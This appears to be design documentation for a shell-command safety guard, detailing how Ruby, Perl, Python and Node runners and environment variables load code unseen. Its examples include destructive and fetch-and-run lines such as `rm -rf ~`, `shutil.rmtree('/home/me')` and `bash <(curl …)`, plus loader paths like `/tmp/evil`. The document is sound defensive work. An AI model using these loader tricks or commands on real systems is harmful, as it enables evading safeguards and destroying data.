`bundle exec CMD` is a runner of the bundle's environment, as `poetry run`
is. It is also `bundler exec`, and past a version, `bundle _2.4.0_ exec`.
`CMD` is judged. An interpreter it starts is read, but never whole. With
`--gemfile DIR/Gemfile` it is judged from `DIR` too, as `uv run --project`
is.

These run `CMD`, which is judged:

- `rbenv exec CMD`, `asdf exec CMD`;
- `rvm VERSION do CMD` (`exec`);
- `chruby-exec VERSION -- CMD`.

`gem exec PROGRAM` runs a gem's program, installing the gem first, as `npx`
does. `PROGRAM` is judged.

`rake -e CODE` (`--execute`, `-p`, `-E`) runs Ruby. It is read but never
whole, since rake loads its own libraries first. rake's options are read as
OptionParser reads them:

- A short one that needs a value takes the rest of its word or the next
  word: `e p E I R r`. That holds in a bundle too: `-qe CODE`.
- A short one takes only the rest of its word when it may have one: `D C j f
  T W`.
- A long one is read by any start of its name that only it has.
  `--execute-p` is `--execute-print`.
- An option the guard cannot place, a word only known when it runs, and a
  library to load (`-r`) are code it does not read, `unknown`.

### Functions in variables

A variable named `BASH_FUNC_name%%` holds a function, `() { … }`. Every bash
that starts with it in its environment defines that function. An older bash
names it `BASH_FUNC_name()`, and the bash 3.2 of macOS
`__BASH_FUNC<name>()`.

The line may set it with a prefix assignment, `env`, `export`, PowerShell's
`${env:BASH_FUNC_name%%}`, `Set-Item`, `SetEnvironmentVariable` and
`Start-Process -Environment`, or cmd's `set`. That line is read with the
definition `name() { … }`, so its commands are judged. A name or a body the
guard cannot read is `unknown`. A variable set to nothing holds none.

### Variables that make Ruby load code

What the line sets in the environment of any program is code a Ruby it
starts loads. That code is not on the line. These variables count, set on
the line or exported:

- `RUBYOPT`, `RAKEOPT` (rake's), `RUBYLIB`;
- `GEM_HOME`, `GEM_PATH`;
- `BUNDLE_PATH`, `BUNDLE_APP_CONFIG`, `BUNDLE_SETTINGS`,
  `BUNDLE_USER_CONFIG`, `BUNDLE_USER_HOME`;
- `RUBYGEMS_GEMDEPS`, `GEMRC`;
- JRuby's `JRUBY_OPTS` and TruffleRuby's `TRUFFLERUBYOPT`, which are
  options, as `RUBYOPT` is;
- the variables the version managers' shims read, to pick the program they
  run and where to look for it. Those are the ones that start with
  `RBENV_`, `PYENV_`, `NODENV_`, `GOENV_`, `ASDF_` or `MISE_`, and
  `SDKMAN_DIR`, `SDKMAN_CANDIDATES_DIR` and `NVM_DIR`.

For the version managers' variables:

- A version such as `3.2.0` is a name in the workspace.
- A folder or a `path:` outside the workspace is `unknown`, "runs a program
  a version manager takes from outside the workspace".
- The folder a manager is in without the variable is not outside the
  workspace for its own variables. Those folders are `$HOME/.pyenv`,
  `.rbenv`, `.nodenv`, `.goenv`, `.asdf`, `.local/share/mise`, `.sdkman`,
  `.nvm`, their `~/` spellings, and a folder in one of them.
- `NVM_DIR` and `SDKMAN_DIR` (and its candidates folder) are judged for the
  scripts a line sources (`.` and `source`). They are judged too for the
  shell functions that run what the folder holds: `nvm` for `NVM_DIR`, `sdk`
  for the sdkman folders. They are not judged for any other program.

Windows reads these names in any case, so a POSIX shell on a Windows machine
does too. So `rubylib=/tmp rake` is `unknown` there, and safe on a POSIX
machine.

The folders and files they name are judged by where they are. A relative
one is judged from the folder the line is in, where a `cd` moved it to. A
temporary folder is outside.

- `RUBYLIB=lib` is safe.
- `RUBYLIB=/tmp/x` is `unknown`, and so is `cd sub && RUBYLIB=../.. ruby
  x.rb`.

`RUBYOPT` is judged by the libraries and load paths of its `-r`, `-I` and
`--require`. A library by name is an installed one. `-W0`, `--yjit` and the
like change nothing loaded. A value only known when it runs, or an option of
`RUBYOPT` the guard cannot place, is `unknown`. `RAKEOPT` is rake's options,
`unknown` for rake.

These are also read as loaders, for every program:

- `IRBRC`, `PRYRC`, `BUNDLE_USER_PLUGIN`, `RAKE_SYSTEM`, `JAVACMD` and
  `RUBY_BUILD_DEFINITIONS`: a file or a folder, judged by where it is.
- `SPEC_OPTS`: the libraries of `-r` and `--require`, the folders of `-I`,
  the files of `-O` and `--options`, and the spec files it names. The long
  name may be any start of it, and the letters may stand in a bundle of
  flags.
- `RUBOCOP_OPTS`, which rubocop reads as more arguments. It is read as
  rubocop's own options are: its libraries, plugins, `-c` and operands.
- rake's `TESTOPTS`, `TESTOPT`, `TEST_OPTS` and `TEST_OPT`: the same, and
  each word that is no option, which rake's test loader requires. rake hands
  them to `sh`. So a value with a shell's syntax or a quote, which
  `Shellwords` would split, is `unknown`.
- the JVM's `JAVA_TOOL_OPTIONS`, `_JAVA_OPTIONS`, `JDK_JAVA_OPTIONS` and
  `JAVA_OPTS`. See below.

The JVM's variables are read for the agents, class path, module path, boot
class path and options file they name, and no other option. They are
`unknown` for these:

- a quote;
- a `$`, a backtick, or a list or redirect a launcher script may hand to a
  shell;
- `-XX:OnError=` and `-XX:OnOutOfMemoryError=`, which run a command;
- what the guard does not read as a path: an `@FILE` of options,
  `-agentlib:`, `-Xrun`, a boot class path of another form,
  `--patch-module` and `--upgrade-module-path`.

### rake, rspec and rubocop

rake sets each `NAME=VALUE` word of its line in its own environment. So
those are read as the line's own are: `rake test TESTOPTS='-r/tmp/evil'`,
`rake test RUBYLIB=/opt/x`, and the ones after a `--` too.

- `TEST` and `SPEC` name the files its tasks run. They are read from its
  environment too, for `rake` only. A value with a shell's syntax is
  `unknown`.
- `-g` (`--system`, not a later `-G`) loads the rakefiles of `~/.rake`.

`rspec` and `rubocop`, and the `ruby` that runs their binstub, load these:

- the libraries of `-r` and `--require`;
- rubocop's `--plugin`, and `-c` (`--config`), a file that names libraries
  to load;
- rspec's folders of `-I`, and the files of `-O` and `--options`;
- rspec's default path and patterns: `--default-path`, `-P`, `--pattern`,
  `--exclude-pattern`. A list is split at its commas. A temporary folder is
  no exception.
- the spec files rspec is given.

Each is judged by where it is. So `rspec ../x_spec.rb` is outside. A folder
that holds the workspace is outside it: `rspec ..`, `rubocop ..`.

A pattern is read as `Dir.glob` reads it, wrapped by rspec in a group of
alternatives. Each brace group is expanded, nested ones too, and each path
it makes is judged. So `spec/{..,y}/../x/*.rb` names `spec/../../x/*.rb`,
which is outside.

These make a pattern a value only known when it runs, `unknown`:

- braces that do not pair;
- a backslash, which a glob drops: `spec/.\./x` is `spec/../x`;
- a value of more than 4 KB;
- more than 64 groups, or 8 levels of them;
- more than 64 paths.

Each bound is checked before any group is expanded. The alternatives are
counted before they are made. Paths that are empty count too: they are
dropped, but each is still a leaf. The steps of the expansion are capped at
512. So the work of one value is bounded by these, not by the length of the
line, nor by what the groups hold.

The options a line sets (`SPEC_OPTS`, `RUBOCOP_OPTS`, rake's `TESTOPTS`) are
in the environment of every command after them. So what a value loads is
worked out once, not for each command. The last 32 values are kept.

The paths of a value's patterns count among the parts it holds, with its
words and lists. A brace group's alternatives add, and its groups multiply.
So does a list at its commas outside the groups: `-P a,b,c` is 3, and `-P
a{b,c},d{e,f},g` is 5. Past 16 parts in one value, or 32 in all the values
held, the line's loaders are `unknown` for every program. So
`SPEC_OPTS='-P spec/{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}'`, of 64 paths, is
`unknown`. Each command judges at most 32 paths, not the line's commands
times the paths of a value.

Without these bounds, take a value of 64 paths of 400 bytes, then commands
to the length limit:

- with the pattern expanded at each command, it took 1.8 s;
- with groups of one alternative besides, 5 s;
- with no pattern, 0.2 s.

Four values of a list of 64 paths at its commas took 1.4 s when such a list
counted no parts.

`rubocop` reads the configuration of the folder of each file it inspects. So
its operands are judged by where they are, as spec files are. So are
`--stdin` and `--list-enabled-cops-for`. Its `-c` is judged as a file that
names libraries.

The options that take the next word are the ones the parsers list: rspec's
`option_parser.rb` and rubocop's `options.rb`. rspec's `-w` and
`--warnings` are not among them.

A word of rake's `TESTOPTS` or of `SPEC_OPTS` that names a file, and
rubocop's `-c`, is a path. It is judged by where it is, whatever its
spelling: `test/../../x.rb` leaves the workspace. It is not judged as a
library. A name with no `/` is a library, and is not judged. But a library
name whose `..` leaves the folder it is looked up in is a path, judged as it
is spelled. So `-r x/../../../../tmp/evil` leaves the workspace.

### Other commands that load or run code

- `rails new --rc FILE` reads options from FILE.
- `gem install PATH.gem` builds the extensions of the gem it unpacks.
- `rbenv install PATH` and `ruby-build PATH FOLDER` run a definition, the
  first word that is no option, which is a script.
- `rvm in DIR do CMD` reads the `.rvmrc` of DIR, and runs CMD there.
- `asdf plugin update` pulls and runs a plugin, as `plugin add` does.
- `asdf plugin add` downloads a plugin.
- `asdf env PLUGIN CMD`, `rvm-exec`, `rvm-shell -c`, `rvm-auto-ruby` and
  `rvm VERSION ruby` run Ruby or its commands.
- `rvm VERSION rake`, `gem` and `irb` run as `rvm VERSION ruby` does.
- `rvm-shell`'s `-c` may stand in a bundle of flags (`-lc`). Without one it
  reads its commands from its input.
- `rvm-exec` takes a version or none, so each reading is judged.
- `chruby-exec VERSION -- CMD` hands the words after the `--` to a shell as
  one line, after `chruby VERSION &&`. A word before the `--` of more than a
  version's characters is a script the line does not show, `unknown`.
- `nocorrect NAME=v cmd` gives `cmd` the assignment, as `time` does.
- `rails new -m`, and `LOCATION=` of `app:template` and `rails:template`,
  are downloads when a URL, and code not read otherwise.
- `gem install -g FILE`, `gem update -g FILE` and `gem build FILE.gemspec`
  evaluate the file: a project file at that path. The `-g` is read as
  OptionParser reads it: `-Ng FILE`, `-gFILE`, `--fil FILE`.
- `gem build` evaluates the gemspec of `-C DIR`, or of the folder.
- `bundle init --gemspec FILE` evaluates the gemspec, so it is judged as a
  project file at that path.
- `bundle config`, written without `--local`, writes the settings every
  bundle of the user reads: `unknown`. Written means `set`, `unset`,
  `--delete`, or `KEY VALUE`.
- `bundle plugin install` downloads and runs a plugin: `unknown`.

The editor of these commands is a command line, judged as any command:

- `bundle open`: `BUNDLER_EDITOR`, `VISUAL`, `EDITOR`;
- `gem open`: `-e`, `GEM_EDITOR`, `VISUAL`, `EDITOR`;
- `rails credentials:edit` and `encrypted:edit`.

### Loaders in loops, traps and functions

Some loaders are set where they apply to commands earlier in the line:

- in a loop;
- after a `trap`, or a function whose body runs a command;
- in a `DEBUG`, `ERR` or `RETURN` trap.

Those are also the loaders of the commands the loop, the trap or the call
runs before it. The variable `LOCATION` counts too, in a command that runs
`app:template` or calls a function when the line runs it.

A variable read by the commands a loop or a trap runs is given them for each
distinct value, up to a count. Past the count, or for a value of more parts
than are read, they are given a value only known when it runs. It is named
after the class of names that overflowed. So the work is that of the
commands. A lower case `rubyopt` is read only where Windows reads names in
any case. So `for i in 1 2; do ruby a.rb; export rubyopt='-W0 …'; done` is
`safe` on a POSIX machine.

Not read:

- the editor of `bundle open` set later in a loop, a trap or a function.
  Only a line that sets it before reads it.
- a Rakefile or a Gemfile the folders above the workspace hold.

### Bundler and Ruby's own paths

`BUNDLE_GEMFILE` is the project's folder, judged as `--gemfile` is, for
those tools too. So is `RUBYGEMS_GEMDEPS`, where `-` is the folder Ruby runs
in.

A Ruby may require `bundler`: `-rbundler/setup`, in any case. The name's `.`
and `..` are resolved as Ruby expands a path. It may be required also by
`--require` and `RUBYOPT`. Such a Ruby sets up the project of the folder it
runs in, once every `-C` and `-X` has moved it. Each of those moves from
where the one before landed. A relative library, load path, script or
`Gemfile` is from there.

A line that gives more libraries than load paths, and more lookups than are
placed one by one, is `unknown` for them.

`ruby -r PATH` and `-I PATH`, and the same of `irb`, `erb` and `pry`, may
load the file at a path outside the workspace. Paths with `~`, a drive, a
share and `.\` count. A temporary folder counts as outside too. That is code the guard
does not read: `unknown`.

`ruby -S NAME …` runs `NAME` from `PATH` with the rest. So `ruby -S` is
judged as that program. That holds only in two cases:

- ruby's other options load nothing and move nowhere: no `-r`, `-I`, `-C`,
  `-X`, `-x`, `-i`;
- in `ruby -S NAME`, `NAME` is a plain word.

A name with a `/` or a `\`, a drive, or `-` is the file it names: `-S
~/x.rb`, `-S /dev/stdin`. It is judged as `ruby PATH` is. `RUBYPATH` is a
variable that loads.

More of Ruby's options:

- `-W`, `-0`, `-T` and `-K` take their level, digits or character. The
  switches after them in the word are read: `-We CODE` is `-W -e`.
- `-I` takes a list of folders, split at `:`, or `;` on Windows. In a line
  for a Windows machine, a POSIX shell's too, a list of folders is split at
  `;`.
- `ruby -C`, `-X` and `-x` move to a folder, judged by where it is.
- A file, folder or library given as a word only known when it runs is
  `unknown`.

`bundle exec WORD`, with one word that holds white space or a shell's
characters, is no program bundler finds. Bundler hands the word to the
system's shell, so it is judged as a line of that shell.

A subcommand of `bundle`, `rbenv`, `gem`, `asdf` or `rvm` only known when it
runs is `unknown`. A command of `bundle` or `gem` written by the start of its
name that only it has is that command: `bundle conf set`, `gem inst -g`. A
start that is no command's, or more than one's, is `unknown`.

`rails` hands what is not its own command to rake. Then rake reads its
options as above, `-e` and `-f` too. The `-f`, `-C`, `-R` and `-I` of rake,
and their long names, are judged by where the file or folder is. Rails' own commands in a
namespace are the ones it has: `credentials:edit`, `encrypted:show`,
`db:system:change`. They are not rake's. A word that only starts as they do
is not one of them.

## Perl

**Perl.** `perl -e CODE` and `perl -E CODE` are read the same way. That
holds for the program named `perl` alone. `perl5`, `perl-rename` and
`prename` are not read as Perl.

The options are read up to the script, or up to the code's own arguments: a
word that is no option, `-` or `--`.

- `-e` and `-E` may stand in a bundle (`-le`, `-lne`), or with the code
  attached (`-eCODE`). There the rest of the word is the code.
- Several `-e` are joined by perl with a line's end into one script. A
  line's end ends no statement. So `-e 'print 1' -e 'unlink "x"'` does not
  parse, and `-e 'print 1;' -e 'unlink "x"'` is read as one.
- `-w`, `-W`, `-X`, `-f`, `-a`, `-l`, and `-0` with its octal or hex digits,
  pass.
- `-n` and `-p` pass too. But perl wraps the code in `while (<>) { … }`. The
  `<>` opens each operand as `open` does with two arguments, and an operand
  that ends in `|` runs a program. So such a line is read for what its code does,
  and is never safe.
- `-i` keeps its own reading: `perl_edits` judges `perl -pi -e 's/a/b/'` as
  an edit, and any other `-i` line is `unknown`.
- Every other option leaves the line not read, `unknown`. They load other
  code, find it elsewhere, read it in another encoding, or do not run it.
  Those are `-M`, `-m`, `-I`, `-x`, `-S`, `-s`, `-d`, `-D`, `-C`, `-F`,
  `-T`, `-t`, `-u`, `-U`, `-c`, `-v`, `-V`, the long options, and any other.

Its input (a here-document, a here-string, `perl -`) is read as code too.
After one of those options it is not read: `perl -I lib <<'PL'`.

Perl code is read whole only as `perl -e CODE` (or `-E`) alone:

- with nothing after it but plain words that are no option. They only fill
  `@ARGV`, which understood code never reads.
- with no other option, no assignment in front of it, and no runner;
- with code Perl is understood in: a small subset, see
  [Code](../code.md#the-strict-subset).

Perls before 5.26 have `.` in `@INC`. `-E` and `use` look there for
`feature.pm` and the like. So the code is read whole only in the
workspace's folder, as `ruby` is: `cd /tmp && perl -e 'print 1'` is
`unknown`.

Some variables, set on the line or exported, change what any `perl` the line
starts loads:

- `PERL5OPT` and `PERL5DB` make it load a module or run code first. A
  non-empty value is `unknown`, "loads Perl code the guard does not read".
- `PERL5LIB` and `PERLLIB` name folders it looks in. They are judged by where
  they are, as `RUBYLIB` is. `PERL5LIB=lib perl x.pl` is safe.
  `PERL5LIB=/tmp/x perl x.pl` is `unknown`, "loads Perl code from outside
  the workspace".

## Where the script is

**Where the script is.** Each interpreter's options are read with its own
table of the options that take a value. So the word after one is its value,
and never the script.

| Interpreter | Options that take a value |
| --- | --- |
| python | `-W`, `-X`, `-Q`, `--check-hash-based-pycs` |
| perl | `-I`, `-M`, `-m`; and `-i`, `-0`, `-l`, `-x`, `-d`, `-D`, `-C`, `-F`, `-V`, which take only the rest of their own word |
| ruby | `-I`, `-r`, `-C`, `-E`, `-K`, `--enable`, `--disable`, `--encoding`, `--external-encoding`, `--internal-encoding`, `--dump`, `--backtrace-limit`, `--crash-report`, `--parser` |
| php | `-c`, `-d`, `-z`, `-t`, `-B`, `-E`, `-S` and their long names. `-f FILE` and `--file FILE` give the script. |
| lua | `-l` |
| node, `tsx`, `ts-node` | `-r`, `-C`, and the long options node's documentation lists with a value: `--require`, `--import`, `--loader`, `--title`, `--env-file` and the rest |
| `ts-node` | also `-P`, `-O`, `-C`, `-I`, `-D` |

So `perl -I lib <<'PL'` and `ruby -r json <<'RB'` have no script. They read
their code from the here-document, and are `unknown`. `python3 -W ignore
<<'PY'` and `node -r dotenv/config <<'JS'` have theirs read.

Node hands any option it does not know to V8. V8's options with a value
take the next word too. So a long option the table does not know, with no
`=`, right before the script, makes that word maybe its value. With an
input handed to node (`node --max-old-space-size 4096 <<'JS'`), node may read
its code from there, and the line is `unknown`.

A word after `--` is the script, whatever it starts with. So `python3 --
--version` runs a file of that name.

A script only known when it runs is `unknown`, `runs a script only known
when it runs`, in every shell. Examples are `python3 $F`, `python3 "$F"`,
`node $(…)`, `python3 <(cat x.py)`, `deno run $F`, `bun $F`, `python %F%`.

A process substitution whose commands download is `run_downloaded`:

- `python3 <(curl -s …)`;
- through a pipeline: `<(curl … | gunzip)`;
- for a shell: `bash <(curl …)`, `source <(wget -qO- …)`;
- one an interpreter or a shell reads from its input: `python3 < <(curl -s
  …)`, `bash < <(curl …)`.

What `xargs` hands on is the files a listing names. That stays a script of
the workspace's: `… | xargs python3`.

The words after the script are its own arguments. For CPython (`python`,
`python3`, `py`) they are not read for inline code either. That holds after
the script, and after the module of `-m`:

- `python3 -m zipfile -c a.zip src` makes an archive;
- `python3 x.py -c 'import os'` hands `x.py` its `-c`.

CPython's table names every option that takes a value, and CPython refuses
one it does not know. So the script is where the table says.

The other Pythons have every word read for inline code:

- IPython reads its own options after the file, where `-c` runs code:
  `ipython x.py -c …`.
- PyPy has long options that take a value the table does not know: `pypy3
  --jit off -c …`.

## Modules that run what they are given

**Modules that run what they are given.** `python -m MODULE` runs the module
in place of a script. It is judged as a script is: `python3 -m pytest` is
safe. But some modules run what they are given:

- `timeit` runs the code it is given;
- `cProfile`, `profile` and `trace` run a script under them;
- `pdb` and `code` read what to run from the input;
- the REPLs `asyncio`, `IPython`, `bpython` and `ptpython` read it from the
  input, as `code` does;
- `xonsh`, the shell, does too, and runs its `-c` code: `python3 -m xonsh
  -c 'rm -rf ~'`.

These are `unknown`, `runs code the guard does not read`. That holds also
attached (`-mtimeit`), and after other options.

IPython's own options are its own table. It reads any
`--Class.trait=value` as a setting. Some of those run code before the
script: `--InteractiveShellApp.code_to_run`, `exec_lines`, `exec_files`,
and the extensions `--ext` loads. So a long option it has that the guard
does not know as harmless makes `ipython x.py` `unknown` too. The harmless
ones are `--no-banner`, `--profile NAME` and the rest.

A module only known when it runs is `unknown`. `-m zipfile -e` and `-m
tarfile -e` unpack (see [Unpacking archives](archives.md#unpacking-archives)).

**Modules loaded before the program.** `NODE_OPTIONS` may load a module:
`--require`, `-r`, `--import`, `--loader`, `--experimental-loader`, also
with `=`, or `_` for `-`. Then every node the program starts loads it first.
That is code the line does not show, a `data:` URL included.

In front of any program, the line is then `unknown`, `loads code through
NODE_OPTIONS that the guard does not read`. A builtin that starts nothing is
the exception: `echo`, `cd`, `export` and the others of `STARTS_NOTHING`.
This holds wherever the value is set:

- a prefix assignment;
- `env`;
- an `export` or an assignment earlier in the line. `NODE_OPTIONS+=` adds to
  the value the line gave it.
- PowerShell's `$env:NODE_OPTIONS = …`, `Set-Item env:NODE_OPTIONS`, and
  `[Environment]::SetEnvironmentVariable`;
- cmd's `set NODE_OPTIONS=…`.

The value is split as node's `ParseNodeOptionsEnvVar` splits it:

- at a space outside double quotes;
- a `"` turns quoting on and off;
- inside quotes, a backslash takes the next character as it is.
  `"--requ\ire"` is `--require`.

A value node cannot split may hold anything. That is a backslash at its end
inside quotes, or a quote left open. A value only known when it runs may
load a module. An `unset NODE_OPTIONS` is not read: it may not run, and the
line stays `unknown`. `NODE_OPTIONS=--max-old-space-size=4096 npm test`
loads nothing, and stays safe.

A module node is told to load on its own line (`node -r ./setup.js
main.js`) is the workspace's code, as the script is. The exception is a
module the line writes (see [Reading more than one unit at a
time](several-units.md#reading-more-than-one-unit-at-a-time)).

Code from a pipe or another redirect is neither: `cat x.py | python3`,
`python3 < x.py`. It stays `unknown`, or `run_downloaded` after a download.

Code that PowerShell or cmd hands to an interpreter stays `unknown`, since
its paths and commands are not POSIX ones.

An interpreter given only a flag that prints and exits (`--version`, `-V`,
`--help`, `-h`) reads no input.

## What the reader itself leaves unknown

**What the reader itself leaves `unknown`.** The reader leaves these
`unknown`:

- code that does not parse;
- `eval`, `exec`, `compile`, `Function` and `vm.*` of anything but a
  literal string. A literal is read as code of its language, at any depth,
  to the same limits as nested scripts.
- a library call that runs the code it is given, or loads code: `timeit`,
  `cProfile.run`, `pickle`, `pdb`, `importlib`;
- `__import__`, `getattr`, `import()` and `require` of a computed name;
- an assignment to a member of a module, of a builtin class, or of
  `process`, `Deno` or `Bun`;
- an alias of a call it cannot follow: `r = os.remove`, `map(fs.unlinkSync,
  files)`;
- a module handed on as a value;
- a read of a path not fully known: `open(sys.argv[1])`;
- a command line or an argument only known when the code runs;
- a `chdir` it cannot place;
- a call it has no row for that is given a path. The reason is `gives a path
  to a call the guard does not read`, or the finding is `read_secret` when
  the path is a key.
- code loaded from outside the workspace. A key among it is `read_secret`.
  The code may come from:
  - a module from the network, also `run_downloaded`;
  - a file outside it: an absolute path, a `file:` URL, `../x.js`;
  - a `data:` URL;
  - a `sys.path` entry outside it;
  - a `PYTHONPATH` or `NODE_OPTIONS` that loads such code.

A program the code starts with an environment the code sets is `unknown`,
with the reason `starts a program with an environment set in the code`. The
variable may be one the shell side judges.

The reader does not follow these names:

- a name bound by nested code;
- a name written with an escape, or not in ASCII.

### Limits

Code too long or nested too deeply to read is `unreadable`. Inline code
longer than the reader's `MAX_LEN` is not read. That limit is 64 KiB, the
same as a line's limit, so a line holds no such code (see [Code: The length
limit](../code.md#the-length-limit)). A line that long is `unreadable`
before its code is looked at. Code the reader stops on is `unknown`, `runs
code the guard does not read`.

A string worked out from names is cut at 4 KB. The strings noted for all
names together, and the paths read out of them, are bounded. So a few
hundred bytes cannot take seconds. A name that went over a limit is dropped,
not read as any string, and a read of it is `unknown`. So no limit makes a
line safe.

Every reading of the line's inline code draws from one `Budget` of the
reader's. That includes the code that code runs inside it, which is read
again for each `Code` act, and to see whether it moves the code's folder.
The budget is made for the line's length at the first reading, and counted
without a clock (see [Code: Limits](../code.md#limits)). So nesting does not
multiply the work:

- Code nested in four `eval`s costs what the line's length allows.
- So does code given in many pieces, each read whole within the bounds of
  its one parse. The budget adds up what each piece's parse cost, where no
  count of that parse sees it.

Each question asked of the same piece is answered from the one tree the
budget keeps for it. Past the budget the reading is stopped, and the code is
not read, whatever it is given with (`-c`, `-e`, its input, a
here-document). So is every piece of the line read after it. That is
`unknown`, `runs code the guard does not read`. The effect is unknown, and
what the line does beside it is kept.

These are stopped the same way:

- JavaScript the grammar reads two ways at once;
- code nested past the depth the reader walks;
- a lexer that goes over the same text again and again.

A chain of thousands of calls, found too deep to read, is `unknown` the same
way.

Inline code with a syntax error is not read through it either. The reader
stops where the grammar starts to recover from the error. So a recovery that
would go round the same tokens with no end costs some milliseconds. The
answer is `unknown`, with what the line does beside it kept. So a delete
beside the error is not found.

So is code in syntax newer than the grammars know, which runs. `python3 -c
"lazy import shutil; shutil.rmtree('/home/me')"` (Python 3.15) is `unknown`
alone. That is a known limit (see [Code: Errors](../code.md#errors)).

`tests/inline.rs` holds all of these, through each way the code is given. It
holds the work of one line's readings, nested from none to four deep, to its
budget. It holds a line of such pieces to the budget's bounds in all.
